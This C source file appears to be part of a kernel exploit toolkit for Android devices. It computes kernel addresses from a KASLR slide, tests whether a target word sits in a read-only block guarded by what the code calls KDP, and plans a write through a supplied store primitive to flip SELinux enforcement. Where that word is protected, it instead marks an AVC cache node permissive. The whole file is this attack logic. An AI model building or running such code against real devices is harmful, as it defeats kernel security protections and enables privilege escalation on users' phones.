/* kdp_target.c - arithmetic and executed write mode for the SELinux flip. */
#include "kdp_target.h"

void kdp_target_compute(uint64_t link, uint64_t slide, uint64_t voff,
                        struct kdp_target *out) {
  uint64_t va = link + slide;
  out->phys = va - voff;
  out->alias = KDP_PAGE_OFFSET + (out->phys - KDP_PHYS_OFFSET);
  out->page = KDP_VMEMMAP_START |
              (((out->phys - KDP_PHYS_OFFSET) >> KDP_PAGE_SHIFT) * KDP_STRUCT_PAGE);
  out->word = out->page + (out->phys & ((1ULL << KDP_PAGE_SHIFT) - 1));
}

uint64_t kdp_block_base(uint64_t descriptor) {
  return descriptor & 0x0000FFFFFFE00000ULL; /* output address bits [47:21] */
}

int kdp_block_ap2(uint64_t descriptor) { return (int)((descriptor >> 7) & 1ULL); }

int kdp_in_block(uint64_t phys, uint64_t descriptor) {
  uint64_t base = kdp_block_base(descriptor);
  return phys >= base && phys < base + (2ULL << 20);
}

int kdp_flip_plan(const struct kdp_target *t, uint32_t value, uint64_t descriptor,
                  struct kdp_write *plan, int *faults) {
  plan[0].kind = KDP_WRITE_DATA;
  plan[0].addr = t->word;
  plan[0].size = 4;
  plan[0].value = value;

  /* the model: a store to a block with AP[2]=1 faults at EL1 */
  *faults = kdp_in_block(t->phys, descriptor) && kdp_block_ap2(descriptor);

  if (plan[0].kind != KDP_WRITE_DATA) return -1;
  if (plan[0].addr != t->word) return -1;
  return 0;
}

int kdp_flip_execute(const struct kdp_target *t, uint32_t value, uint64_t descriptor,
                     kdp_store_fn store, void *ctx, struct kdp_write *plan,
                     unsigned *writes, int *faults) {
  *writes = 0;
  if (kdp_flip_plan(t, value, descriptor, plan, faults) != 0) return -1;
  if (*faults) return 1; /* KDP refuses: no store is issued at all */
  store(plan[0].addr, plan[0].size, plan[0].value, ctx);
  *writes = 1;
  return 0;
}

int kdp_avc_plan(uint64_t node, uintptr_t kdp_page, uint32_t flags_before,
                 struct kdp_avc_flip *out) {
  uint64_t target;

  if (node == 0) return -1;
  target = node + KDP_AVC_NODE_FLAGS_OFF;
  if (kdp_page != 0 &&
      (target & ~(uint64_t)0xfff) == ((uint64_t)kdp_page & ~(uint64_t)0xfff)) {
    return -1; /* inside the KDP-protected page: refuse, as for the word */
  }
  out->target = target;
  out->before = flags_before;
  out->after = flags_before | KDP_AVD_FLAGS_PERMISSIVE;
  return 0;
}

int kdp_avc_decision(uint32_t enforced, uint32_t flags, uint32_t allowed,
                     uint32_t requested) {
  if ((requested & ~allowed) == 0) return 0; /* fast path: already allowed */
  if (enforced && !(flags & KDP_AVD_FLAGS_PERMISSIVE)) return -13;
  return 0;
}
